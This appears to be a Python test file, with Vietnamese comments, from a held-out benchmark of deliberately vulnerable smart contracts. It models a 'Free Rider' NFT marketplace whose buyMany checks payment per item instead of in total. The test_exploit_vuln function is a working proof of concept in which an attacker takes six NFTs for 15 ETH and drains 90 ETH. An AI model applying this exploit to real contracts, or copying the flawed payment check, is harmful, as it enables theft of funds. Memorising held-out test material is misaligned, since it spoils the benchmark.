"""
Heldout freerider/Marketplace (.sol): buyMany so msg.value với giá TỪNG món, và trả tiền cho chủ MỚI của NFT.
Bối cảnh: deployer chào bán 6 NFT, mỗi món 15 ETH; chợ có sẵn 90 ETH; attacker có 15 ETH.
Kịch bản: attacker gọi buyMany(6 món) chỉ với 15 ETH → nhận 6 NFT và còn được chợ "trả" 6 × 15 ETH.
"""
import boa
import pytest

from tests.conftest import E18, load_heldout

GROUP, EXT = "freerider", ".sol"
PRICE = 15 * E18
IDS = list(range(6))


@pytest.fixture
def setup(deployer):
    nft = load_heldout(GROUP, "FreeRiderNFT.sol")
    boa.env.set_balance(deployer, 90 * E18)
    market = load_heldout(GROUP, "Vuln_Marketplace" + EXT, nft.address, value=90 * E18)
    for i in IDS:
        nft.mint(deployer, i)
    nft.setApprovalForAll(market.address, True)
    market.offerMany(IDS, [PRICE] * len(IDS))
    return market, nft


def test_normal_usage(setup, alice):
    """Người không sở hữu không chào bán được; trả thiếu thì revert; trả đủ thì nhận NFT, món đó hết được chào bán."""
    market, nft = setup
    with boa.env.prank(alice), boa.reverts("not owner"):
        market.offerMany([0], [E18])
    boa.env.set_balance(alice, PRICE)
    with boa.env.prank(alice):
        with boa.reverts("insufficient payment"):
            market.buyMany([0], value=PRICE - 1)
        market.buyMany([0], value=PRICE)
    assert nft.ownerOf(0) == alice and market.offers(0) == 0 and market.offersCount() == 5


def test_exploit_vuln(setup, attacker):
    market, nft = setup
    boa.env.set_balance(attacker, PRICE)
    with boa.env.prank(attacker):
        market.buyMany(IDS, value=PRICE)
    assert all(nft.ownerOf(i) == attacker for i in IDS)
    assert boa.env.get_balance(attacker) == 6 * PRICE                    # trả 15, nhận lại 90
